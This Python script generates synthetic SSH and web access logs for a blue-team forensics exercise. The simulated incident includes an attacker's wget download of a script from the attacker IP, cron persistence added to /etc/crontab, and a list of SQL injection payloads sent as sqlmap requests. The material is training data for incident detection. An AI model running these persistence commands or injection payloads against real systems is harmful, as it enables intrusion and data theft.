#!/usr/bin/env python3
"""
Generates realistic-looking (synthetic) logs for the Module 07 blue-team / DFIR exercise
into labs/blue-team/logs/. Deterministic. Uses documentation IP ranges (RFC 5737).

Story (instructor only — see INSTRUCTOR_GUIDE.md for the answer key):
  - background noise: normal logins, cron, web traffic
  - an SSH brute-force from one IP, ending in a successful login
  - the attacker downloads a script and adds cron persistence
  - a separate IP probes the web app with SQL injection
"""
import random
from datetime import datetime, timedelta
from pathlib import Path

OUT = Path(__file__).resolve().parent / "logs"
OUT.mkdir(exist_ok=True)
rng = random.Random(42)

HOST = "web01"
BRUTE_IP = "203.0.113.45"
SQLI_IP = "198.51.100.23"
GOOD_IPS = ["192.0.2.10", "192.0.2.11", "192.0.2.25"]
start = datetime(2026, 11, 20, 0, 0, 0)

auth, access = [], []


def ts(t):
    return t.strftime("%b %d %H:%M:%S")


def sshd(t, msg):
    auth.append((t, f"{ts(t)} {HOST} sshd[{rng.randint(1000, 65000)}]: {msg}"))


# background: legitimate logins and cron across the day
t = start
while t < start + timedelta(hours=24):
    t += timedelta(minutes=rng.randint(20, 90))
    ip = rng.choice(GOOD_IPS)
    user = rng.choice(["deploy", "alice", "bob"])
    sshd(t, f"Accepted publickey for {user} from {ip} port {rng.randint(40000, 60000)} ssh2: ED25519 SHA256:{rng.getrandbits(64):x}")
    auth.append((t + timedelta(seconds=1), f"{ts(t + timedelta(seconds=1))} {HOST} CRON[{rng.randint(1000, 9000)}]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)"))

# attack: brute force 02:14 → 02:31, success as 'backup'
t = start + timedelta(hours=2, minutes=14)
users = ["root", "admin", "test", "oracle", "ubuntu", "backup"]
for i in range(240):
    t += timedelta(seconds=rng.randint(2, 6))
    u = users[i % len(users)]
    port = rng.randint(30000, 65000)
    if u in ("root", "backup"):
        sshd(t, f"Failed password for {u} from {BRUTE_IP} port {port} ssh2")
    else:
        sshd(t, f"Failed password for invalid user {u} from {BRUTE_IP} port {port} ssh2")
t += timedelta(seconds=4)
compromise = t
sshd(t, f"Accepted password for backup from {BRUTE_IP} port 51515 ssh2")
auth.append((t + timedelta(seconds=1), f"{ts(t + timedelta(seconds=1))} {HOST} systemd-logind[612]: New session 4711 of user backup."))
t2 = t + timedelta(minutes=2)
auth.append((t2, f"{ts(t2)} {HOST} sudo:   backup : TTY=pts/1 ; PWD=/home/backup ; USER=root ; COMMAND=/usr/bin/wget -q http://{BRUTE_IP}:8000/x.sh -O /tmp/.x.sh"))
t3 = t2 + timedelta(seconds=40)
auth.append((t3, f"{ts(t3)} {HOST} sudo:   backup : TTY=pts/1 ; PWD=/home/backup ; USER=root ; COMMAND=/usr/bin/bash -c echo '*/5 * * * * root /tmp/.x.sh' >> /etc/crontab"))
t4 = t3 + timedelta(minutes=5)
auth.append((t4, f"{ts(t4)} {HOST} CRON[7777]: (root) CMD (/tmp/.x.sh)"))

auth.sort(key=lambda x: x[0])
(OUT / "auth.log").write_text("\n".join(line for _, line in auth) + "\n")

# web access log
paths = ["/", "/products", "/products?id=3", "/cart", "/login", "/static/app.js", "/api/v1/items"]
agents_ok = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_1)"]
t = start
while t < start + timedelta(hours=24):
    t += timedelta(seconds=rng.randint(10, 120))
    access.append((t, f'{rng.choice(GOOD_IPS)} - - [{t.strftime("%d/%b/%Y:%H:%M:%S")} +0000] "GET {rng.choice(paths)} HTTP/1.1" 200 {rng.randint(300, 9000)} "-" "{rng.choice(agents_ok)}"'))

payloads = ["1'", "1' OR '1'='1", "1 UNION SELECT NULL--", "1 UNION SELECT NULL,NULL--",
            "1 UNION SELECT username,password FROM users--", "1;WAITFOR DELAY '0:0:5'--", "1 AND SLEEP(5)--"]
t = start + timedelta(hours=14, minutes=3)
for p in payloads * 3:
    t += timedelta(seconds=rng.randint(1, 4))
    code = 500 if "'" in p and "OR" not in p else 200
    q = p.replace(" ", "%20").replace("'", "%27")
    access.append((t, f'{SQLI_IP} - - [{t.strftime("%d/%b/%Y:%H:%M:%S")} +0000] "GET /products?id={q} HTTP/1.1" {code} {rng.randint(200, 5000)} "-" "sqlmap/1.8#stable (https://sqlmap.org)"'))

access.sort(key=lambda x: x[0])
(OUT / "access.log").write_text("\n".join(line for _, line in access) + "\n")

print(f"Logs written to {OUT} (compromise at {compromise:%Y-%m-%d %H:%M:%S})")
